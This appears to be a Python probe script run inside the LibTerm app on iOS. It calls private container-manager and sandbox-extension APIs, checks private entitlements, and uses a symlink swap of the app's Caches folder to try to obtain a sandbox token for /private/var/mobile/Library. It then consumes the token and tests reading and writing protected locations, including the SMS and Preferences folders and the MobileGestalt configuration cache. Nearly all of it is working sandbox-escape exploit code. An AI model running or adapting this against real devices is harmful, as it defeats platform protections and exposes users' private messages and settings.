#!/usr/bin/env python3
"""mg_probe.py v3 — test /private/var/mobile/Library + ConfigurationFiles"""
import ctypes, errno, os

LIB = "/private/var/mobile/Library"
VARL = "/var/mobile/Library"
CF_DIR = "/private/var/containers/Shared/SystemGroup/systemgroup.com.apple.mobilegestaltcache/Library/Caches/ConfigurationFiles"
CF_DIR2 = "/private/var/containers/Shared/SystemGroup/systemgroup.com.apple.configurationprofiles/Library/ConfigurationProfiles"

cm = ctypes.CDLL('/usr/lib/system/libsystem_containermanager.dylib')
xpc = ctypes.CDLL('/usr/lib/system/libxpc.dylib')
libc = ctypes.CDLL('libSystem.dylib')

libc.sandbox_extension_consume.restype = ctypes.c_int64
libc.sandbox_extension_consume.argtypes = [ctypes.c_char_p]
libc.sandbox_extension_release.restype = ctypes.c_int
libc.sandbox_extension_release.argtypes = [ctypes.c_int64]
libc.free.argtypes = [ctypes.c_void_p]

xpc.xpc_array_create.restype = ctypes.c_void_p
xpc.xpc_array_create.argtypes = [ctypes.c_void_p, ctypes.c_size_t]
xpc.xpc_string_create.restype = ctypes.c_void_p
xpc.xpc_string_create.argtypes = [ctypes.c_char_p]
xpc.xpc_array_append_value.argtypes = [ctypes.c_void_p, ctypes.c_void_p]
xpc.xpc_release.argtypes = [ctypes.c_void_p]

cm.container_query_create.restype = ctypes.c_void_p
cm.container_query_create.argtypes = []
cm.container_query_set_class.argtypes = [ctypes.c_void_p, ctypes.c_uint64]
cm.container_query_set_group_identifiers.argtypes = [ctypes.c_void_p, ctypes.c_void_p]
HAS_SET_IDS = hasattr(cm, 'container_query_set_identifiers')
if HAS_SET_IDS:
    cm.container_query_set_identifiers.argtypes = [ctypes.c_void_p, ctypes.c_void_p]
cm.container_query_operation_set_part.argtypes = [ctypes.c_void_p, ctypes.c_uint64]
cm.container_query_operation_set_flags.argtypes = [ctypes.c_void_p, ctypes.c_uint64]
cm.container_query_get_single_result.restype = ctypes.c_void_p
cm.container_query_get_single_result.argtypes = [ctypes.c_void_p]
cm.container_query_free.argtypes = [ctypes.c_void_p]
cm.container_object_get_path.restype = ctypes.c_char_p
cm.container_object_get_path.argtypes = [ctypes.c_void_p]
cm.container_copy_sandbox_token.restype = ctypes.c_void_p
cm.container_copy_sandbox_token.argtypes = [ctypes.c_void_p]
cm.container_object_free.argtypes = [ctypes.c_void_p]

try:
    sec = ctypes.CDLL('/System/Library/Frameworks/Security.framework/Security')
    sec.SecTaskCreateFromSelf.restype = ctypes.c_void_p
    sec.SecTaskCreateFromSelf.argtypes = [ctypes.c_void_p]
    sec.SecTaskCopyValueForEntitlement.restype = ctypes.c_void_p
    sec.SecTaskCopyValueForEntitlement.argtypes = [ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p]
    cf = ctypes.CDLL('/System/Library/Frameworks/CoreFoundation.framework/CoreFoundation')
    cf.CFRelease.restype = None
    cf.CFRelease.argtypes = [ctypes.c_void_p]
    cf.CFStringCreateWithCString.restype = ctypes.c_void_p
    cf.CFStringCreateWithCString.argtypes = [ctypes.c_void_p, ctypes.c_char_p, ctypes.c_uint32]
    cf.CFBooleanGetValue.restype = ctypes.c_bool
    cf.CFBooleanGetValue.argtypes = [ctypes.c_void_p]
    cf.CFGetTypeID.restype = ctypes.c_ulong
    cf.CFGetTypeID.argtypes = [ctypes.c_void_p]
    cf.CFBooleanGetTypeID.restype = ctypes.c_ulong
    cf.CFBooleanGetTypeID.argtypes = []
    HAVE_SEC = True
except Exception:
    HAVE_SEC = False

def has_ent(key):
    if not HAVE_SEC: return None
    try:
        t = sec.SecTaskCreateFromSelf(None)
        if not t: return None
        k = cf.CFStringCreateWithCString(None, key.encode(), 0x08000100)
        v = sec.SecTaskCopyValueForEntitlement(t, k, None)
        cf.CFRelease(k); cf.CFRelease(t)
        if not v: return False
        r = cf.CFBooleanGetValue(v) if cf.CFGetTypeID(v) == cf.CFBooleanGetTypeID() else True
        cf.CFRelease(v)
        return bool(r)
    except Exception:
        return None

def q(klass, groups=None, part=None, flags=None, use_identifiers=False):
    qq = cm.container_query_create()
    if not qq: return None, None, "qq=NULL"
    cm.container_query_set_class(qq, klass)
    if groups is not None:
        arr = xpc.xpc_array_create(None, 0)
        for g in groups:
            sv = xpc.xpc_string_create(g.encode())
            xpc.xpc_array_append_value(arr, sv)
            xpc.xpc_release(sv)
        if use_identifiers and HAS_SET_IDS:
            cm.container_query_set_identifiers(qq, arr)
        else:
            cm.container_query_set_group_identifiers(qq, arr)
        xpc.xpc_release(arr)
    if part is not None: cm.container_query_operation_set_part(qq, part)
    if flags is not None: cm.container_query_operation_set_flags(qq, flags)
    obj = cm.container_query_get_single_result(qq)
    if not obj:
        cm.container_query_free(qq); return None, None, "NULL"
    p = cm.container_object_get_path(obj)
    t = cm.container_copy_sandbox_token(obj)
    path = ctypes.string_at(p).decode() if p else None
    tok = None
    if t:
        try: tok = ctypes.string_at(t).decode(errors="replace")
        finally: libc.free(t)
    cm.container_object_free(obj); cm.container_query_free(qq)
    return path, tok, None

def try_read(p, label):
    try:
        with open(p, "rb") as f: f.read(1)
        print("  %-45s READ=OK" % label, flush=True); return True
    except OSError as e:
        print("  %-45s READ=ERR %d (%s)" % (label, e.errno, errno.errorcode.get(e.errno,"?")), flush=True); return False

def try_write(d, label):
    f = d + "/.probe_w"
    try: os.unlink(f)
    except OSError: pass
    try:
        fd = os.open(f, os.O_WRONLY|os.O_CREAT|os.O_EXCL, 0o600); os.close(fd)
        try: os.unlink(f)
        except OSError: pass
        print("  %-45s WRITE=OK" % label, flush=True); return True
    except OSError as e:
        print("  %-45s WRITE=ERR %d (%s)" % (label, e.errno, errno.errorcode.get(e.errno,"?")), flush=True); return False

print("="*60, flush=True)
print("v3 probe — mobile/Library + ConfigurationFiles", flush=True)
print("="*60, flush=True)

print("\n[1] Entitlements", flush=True)
for k in [
    "com.apple.private.security.container-manager",
    "com.apple.private.security.storage.AppDataContainers",
    "com.apple.private.security.storage.SystemGroupContainer",
    "com.apple.private.security.storage.MobileLibrary",
    "com.apple.private.security.storage.MobilePreferences",
    "com.apple.security.application-groups",
    "com.apple.developer.siri",
    "com.apple.private.security.storage.AppGroup",
    "com.apple.private.security.storage.SystemGroup",
]:
    print("  %-60s -> %s" % (k, has_ent(k)), flush=True)

print("\n[2] Baseline paths", flush=True)
for p, lbl in [
    (LIB, "LIB"),
    (LIB+"/Caches", "LIB/Caches"),
    (LIB+"/Preferences", "LIB/Preferences"),
    (VARL, "VARL"),
    (CF_DIR, "CF_DIR"),
    (CF_DIR2, "CF_DIR2"),
]:
    try:
        st = os.stat(p)
        print("  STAT-OK  %-20s size=%-8d dir=%s" % (lbl, st.st_size, os.path.isdir(p)), flush=True)
    except OSError as e:
        print("  STAT-ERR %-20s errno=%d (%s)" % (lbl, e.errno, errno.errorcode.get(e.errno,"?")), flush=True)

print("\n[3] Container query — class 0..20 + group.libterm", flush=True)
app_group = "group.libterm"
found_data_class = None
found_data_path = None
for k in range(0, 21):
    p, t, e = q(k, groups=[app_group])
    tl = len(t) if t else 0
    tag = ""
    if p:
        if "/Data/Application/" in p: tag = " ★APP_DATA"
        elif "/Shared/AppGroup/" in p: tag = " ★APP_GROUP"
        elif "/Shared/SystemGroup/" in p: tag = " ★SYS_GROUP"
    print("  class=%2d tok=%4d %s %s%s" % (k, tl, p, e or "", tag), flush=True)
    if p and "/Data/Application/" in p and found_data_class is None:
        found_data_class, found_data_path = k, p

print("\n[4] Container query — class 7 + bundle ids (both identifiers and group)", flush=True)
for bid in ["com.zhang.LibTerm", "com.zhang.libterm", "com.zhang.LibTermApp",
            "com.apple.Preferences", "com.apple.springboard", "com.apple.mobilesafari"]:
    for use_ids in [False, True]:
        p, t, e = q(7, groups=[bid], use_identifiers=use_ids)
        if p:
            print("  bid=%s ids=%s -> %s" % (bid, use_ids, p), flush=True)

print("\n[5] Class 7 + group.libterm × part × flags", flush=True)
for part in range(0, 8):
    for flags in [0x900000001, 0x8100000000, 0x900000000, 0x800000000, 0x1, 0]:
        p, t, e = q(7, groups=[app_group], part=part, flags=flags)
        if p or t:
            tl = len(t) if t else 0
            print("  part=%d flags=%s -> path=%s tok=%d" % (part, hex(flags), p, tl), flush=True)

print("\n[6] Symlink trick", flush=True)
if not found_data_path:
    cwd = os.getcwd()
    if "/Data/Application/" in cwd:
        found_data_path = cwd
        found_data_class = 7
        print("  using cwd as base: %s" % cwd, flush=True)

tok = None
if found_data_path:
    caches = found_data_path + "/Library/Caches"
    bak = caches + ".probe_bak"
    os.makedirs(os.path.dirname(caches), exist_ok=True)
    if os.path.lexists(bak): os.unlink(bak)
    if os.path.islink(caches): os.unlink(caches)
    if not os.path.exists(caches): os.makedirs(caches)
    try:
        os.rename(caches, bak)
        os.symlink(LIB, caches)
        print("  symlink: %s -> %s" % (caches, LIB), flush=True)
        for part in range(0, 8):
            for flags in [0x900000001, 0x8100000000, 0x900000000, 0x800000000, 0x1, None]:
                p, t, e = q(found_data_class, groups=[app_group], part=part, flags=flags)
                tl = len(t) if t else 0
                tp = [x for x in (t or "").split(";") if x.startswith("/")]
                match = any(LIB in x or VARL in x for x in tp)
                if tl > 0 or match:
                    print("  part=%d flags=%s tok=%d paths=%s%s" % (part, flags if flags is None else hex(flags), tl, tp[:1], " ★MATCH" if match else ""), flush=True)
                if match:
                    tok = t
                    break
            if tok: break
    finally:
        if os.path.islink(caches): os.unlink(caches)
        if os.path.lexists(bak): os.rename(bak, caches)
        print("  restored", flush=True)
else:
    print("  no base container", flush=True)

print("\n[7] Consume + test mobile/Library", flush=True)
handles = []
if tok:
    h = libc.sandbox_extension_consume(tok.encode())
    print("  consume -> handle=%d" % h, flush=True)
    if h >= 0: handles.append(h)

print("\n  READ tests:")
for p, lbl in [
    (LIB, "LIB"),
    (LIB+"/Caches", "LIB/Caches"),
    (LIB+"/Preferences", "LIB/Preferences"),
    (LIB+"/SMS", "LIB/SMS"),
    (VARL, "VARL"),
    (VARL+"/Caches", "VARL/Caches"),
    (CF_DIR, "CF_DIR"),
    (CF_DIR2, "CF_DIR2"),
]:
    try_read(p, lbl)

print("\n  WRITE tests (O_CREAT|O_EXCL):")
try_write(LIB, "LIB")
try_write(LIB+"/Preferences", "LIB/Preferences")
try_write(LIB+"/Caches", "LIB/Caches")
try_write(CF_DIR, "CF_DIR")

for h in handles:
    libc.sandbox_extension_release(h)
    print("  released %d" % h, flush=True)

print("\n=== DONE ===", flush=True)